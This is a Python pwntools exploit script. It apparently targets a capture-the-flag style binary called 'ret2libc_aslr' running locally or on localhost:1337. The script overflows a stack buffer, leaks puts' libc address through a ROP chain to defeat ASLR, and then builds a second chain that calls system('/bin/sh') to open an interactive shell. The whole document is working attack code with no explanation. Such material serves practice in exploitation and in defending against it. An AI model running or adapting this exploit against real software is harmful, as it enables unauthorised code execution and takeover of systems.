#!/usr/bin/env python3
from pwn import *

context.binary = elf = ELF('./ret2libc_aslr', checksec=False)
libc = ELF('libc.so.6', checksec=False)
context.gdb_binary = "pwndbg"
context.terminal = ["ptyxis","--"]

def conn():
    if args.REMOTE:
        return remote('localhost', 1337)
    else:
        return process(elf.path)

p = conn()

#gdb.attach(p)

OFFSET_TO_RIP = 64+8
PUTS_PLT = elf.plt["puts"]
PUTS_GOT = elf.got["puts"]
rdi_gadget = 0x00000000004011ff


p.recvuntil(b"your wish: ")

payload = flat(
    b"A"*OFFSET_TO_RIP,
    p64(rdi_gadget), p64(PUTS_GOT),
    p64(PUTS_PLT),
    p64(elf.sym["main"])
)
p.sendline(payload)
p.recvline()

raw_data = p.recvline().strip()
puts_address = u64(raw_data.ljust(8, b"\x00"))
libc.address = puts_address - libc.sym["puts"]
log.info("Libc address: " + hex(libc.address))

p.recvuntil(b"your wish: ")

ret_gadget = 0x000000000040101a

BIN_SH = next(libc.search(b"/bin/sh\x00"))
SYSTEM = libc.sym["system"]

payload2 = flat(
    b"A"*OFFSET_TO_RIP,
    p64(ret_gadget),
    p64(rdi_gadget), p64(BIN_SH),
    p64(SYSTEM)
)


p.sendline(payload2)


p.interactive()
